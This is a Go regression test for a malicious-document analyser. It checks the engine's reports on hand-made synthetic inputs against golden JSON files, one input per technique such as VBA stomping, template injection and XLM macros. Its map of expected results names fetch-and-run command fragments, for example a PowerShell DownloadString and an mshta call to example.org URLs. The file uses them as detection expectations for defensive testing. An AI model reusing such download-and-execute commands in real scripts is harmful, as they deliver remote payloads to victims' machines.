package maldoctrace

// Golden-file regression corpus (#40).
//
// testdata/regression holds synthetic inputs, one per technique the engine
// handles. Each input has a sibling "<input>.golden.json" with the fields this
// test compares: verdict, risk score, status, format, macro state, static
// finding kinds, commands, decoded payloads (with their content), files
// written or embedded, the indicator list, and the same fields for every file
// found inside (child reports).
//
// A change in behaviour shows up as a diff of that JSON. Refresh the goldens
// with:
//
//	go test -run TestRegressionCorpus -update .
//
// Real samples never go in here: every input is written by hand, the binary
// ones by the code in regression_inputs_test.go.

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/json"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"reflect"
	"sort"
	"strings"
	"testing"

	"github.com/debugactiveprocess/MaldocTrace/report"
)

var updateCorpusGolden = flag.Bool("update", false, "rewrite the regression corpus golden files")

const corpusDir = "testdata/regression"

// corpusShows is what the golden file of each input has to hold for the
// input to exercise its technique: a finding, a command, a payload. A golden
// written with -update from a broken input (or a broken engine) fails here
// instead of freezing the mistake.
var corpusShows = map[string][]string{
	"doc_vba_stomping.doc":              {"vba_stomping", "http://example.org/stomped.hta"},
	"docx_altchunk_rtf.docx":            {"altchunk", "template_injection", "http://example.org/t.dotm"},
	"lnk_padded_arguments.pdf.lnk":      {"lnk_padded_arguments", "lnk_icon_spoofing", "Write-Host hi"},
	"pdf_openaction.pdf":                {"pdf_auto_action", "http://example.org/landing"},
	"rtf_equation_destination_junk.rtf": {"equation_editor_exploit"},
	"vba_macro_shell.bas":               {"DownloadString('http://example.org/a.ps1')"},
	"vba_selfmod_vbe.bas":               {"vba_code_modification", "cmd.exe /c echo stage2"},
	"vbs_loader.vbs":                    {"PowerShell EncodedCommand", "http://example.org/loader.txt"},
	"vbs_second_stage.vbs":              {"wscript.exe stage.vbs", "script_stage"},
	"xls_ole2link.xls":                  {"external_ole", "http://example.org/payload.hta"},
	"xls_velvetsweatshop_xlm.xls":       {"hidden_macrosheet", "mshta http://example.org/a.hta"},
	"xlsb_xlm_openurl.xlsb":             {"xlm_auto_open", `C:\\Test\\test.exe`, "http://example.org/1000.png"},
}

// corpusGolden is the part of a report the corpus pins. Anything timing
// dependent (duration, storage times) stays out.
type corpusGolden struct {
	Verdict        string   `json:"verdict"`
	RiskScore      int      `json:"risk_score"`
	Status         string   `json:"status"`
	Format         string   `json:"format"`
	Macros         string   `json:"macros"`
	StaticFindings []string `json:"static_findings"`
	Commands       []string `json:"commands"`
	// DecodedPayloads and Artifacts keep the order of the report: payload
	// and artifact numbers are part of what it shows.
	DecodedPayloads []corpusPayload  `json:"decoded_payloads"`
	Artifacts       []corpusArtifact `json:"artifacts"`
	Indicators      []string         `json:"indicators"`
	Children        []corpusChild    `json:"children"`
}

// corpusPayload pins a decoded payload by its content, so a decoder that
// still runs but returns something else shows up.
type corpusPayload struct {
	Kind string `json:"kind"`
	// Content is the text as reported; long content is pinned by its
	// SHA-256 instead.
	Content string `json:"content"`
}

type corpusArtifact struct {
	Path     string `json:"path"`
	FileType string `json:"file_type"`
	SHA256   string `json:"sha256"`
}

type corpusChild struct {
	Source string       `json:"source"`
	Name   string       `json:"name"`
	Report corpusGolden `json:"report"`
}

// corpusMaxContent is the longest payload content written out in a golden.
const corpusMaxContent = 2048

func corpusContent(p report.DecodedPayload) string {
	text := p.Content
	if p.NormalizedContent != "" {
		text = p.NormalizedContent
	}
	if len(text) > corpusMaxContent {
		return fmt.Sprintf("sha256:%x (%d bytes)", sha256.Sum256([]byte(text)), len(text))
	}
	return text
}

func corpusGoldenOf(r *report.Report) corpusGolden {
	g := corpusGolden{
		Verdict:         r.Verdict,
		RiskScore:       r.RiskScore,
		Status:          r.Status,
		Format:          r.Format,
		Macros:          r.Macros,
		StaticFindings:  []string{},
		Commands:        []string{},
		DecodedPayloads: []corpusPayload{},
		Artifacts:       []corpusArtifact{},
		Indicators:      []string{},
		Children:        []corpusChild{},
	}
	for _, f := range r.StaticFindings {
		g.StaticFindings = append(g.StaticFindings, f.Kind)
	}
	for _, c := range r.Commands {
		g.Commands = append(g.Commands, c.CommandLine)
	}
	for _, i := range r.Indicators {
		g.Indicators = append(g.Indicators, i.Type+" "+i.Value)
	}
	for _, p := range r.DecodedPayloads {
		g.DecodedPayloads = append(g.DecodedPayloads, corpusPayload{Kind: p.Kind, Content: corpusContent(p)})
	}
	for _, a := range r.Artifacts {
		g.Artifacts = append(g.Artifacts, corpusArtifact{Path: a.Path, FileType: a.FileType, SHA256: a.SHA256})
	}
	for _, c := range r.Children {
		if c.Report != nil {
			g.Children = append(g.Children, corpusChild{Source: c.Source, Name: c.Name, Report: corpusGoldenOf(c.Report)})
		}
	}
	sort.Strings(g.StaticFindings)
	sort.Strings(g.Commands)
	sort.Strings(g.Indicators)
	return g
}

// corpusJSON is the text of a golden file. <, > and & stay as they are:
// commands are full of them and the file is meant to be read.
func corpusJSON(g corpusGolden) ([]byte, error) {
	var b bytes.Buffer
	enc := json.NewEncoder(&b)
	enc.SetEscapeHTML(false)
	enc.SetIndent("", "  ")
	err := enc.Encode(g)
	return b.Bytes(), err
}

// TestRegressionCorpus runs every input in testdata/regression and diffs the
// result against its golden file.
func TestRegressionCorpus(t *testing.T) {
	entries, err := os.ReadDir(corpusDir)
	if err != nil {
		t.Fatalf("corpus directory %s: %v", corpusDir, err)
	}

	inputs := 0
	for _, e := range entries {
		name := e.Name()
		// A golden left behind by a renamed or deleted input tests nothing.
		if input, ok := strings.CutSuffix(name, ".golden.json"); ok {
			if _, err := os.Stat(filepath.Join(corpusDir, input)); err != nil {
				t.Errorf("golden file %s has no input: delete it", name)
			}
		}
		// Golden files and the directory README are not inputs.
		if e.IsDir() || filepath.Ext(name) == ".json" || filepath.Ext(name) == ".md" {
			continue
		}
		inputs++
		path := filepath.Join(corpusDir, name)
		t.Run(name, func(t *testing.T) {
			data, err := os.ReadFile(path)
			if err != nil {
				t.Fatalf("read input: %v", err)
			}

			got := corpusGoldenOf(AnalyzeFromBytes(context.Background(), data, path, Options{}))

			shows := corpusShows[name]
			if len(shows) == 0 {
				t.Errorf("no entry in corpusShows: say what the golden file of %s must hold", name)
			}
			if gotJSON, err := corpusJSON(got); err != nil {
				t.Fatalf("encode report: %v", err)
			} else {
				for _, want := range shows {
					if !strings.Contains(string(gotJSON), want) {
						t.Errorf("the report does not show %q, the technique this input is for:\n%s", want, gotJSON)
					}
				}
			}
			if t.Failed() {
				return // do not write or compare a golden of something else
			}

			goldenPath := path + ".golden.json"
			if *updateCorpusGolden {
				b, err := corpusJSON(got)
				if err != nil {
					t.Fatalf("encode golden: %v", err)
				}
				if err := os.WriteFile(goldenPath, b, 0o644); err != nil {
					t.Fatalf("write golden: %v", err)
				}
				return
			}

			b, err := os.ReadFile(goldenPath)
			if err != nil {
				t.Fatalf("no golden file %s: run `go test -run TestRegressionCorpus -update .` and review the diff", goldenPath)
			}
			var want corpusGolden
			dec := json.NewDecoder(bytes.NewReader(b))
			dec.DisallowUnknownFields()
			if err := dec.Decode(&want); err != nil {
				t.Fatalf("decode %s: %v", goldenPath, err)
			}
			if !reflect.DeepEqual(got, want) {
				gotJSON, _ := corpusJSON(got)
				t.Fatalf("report changed for %s\nwant: %s\ngot:  %s\nif the new behaviour is intended, refresh with `go test -run TestRegressionCorpus -update .`", name, b, gotJSON)
			}
		})
	}

	if inputs == 0 {
		t.Fatalf("no inputs in %s", corpusDir)
	}
}
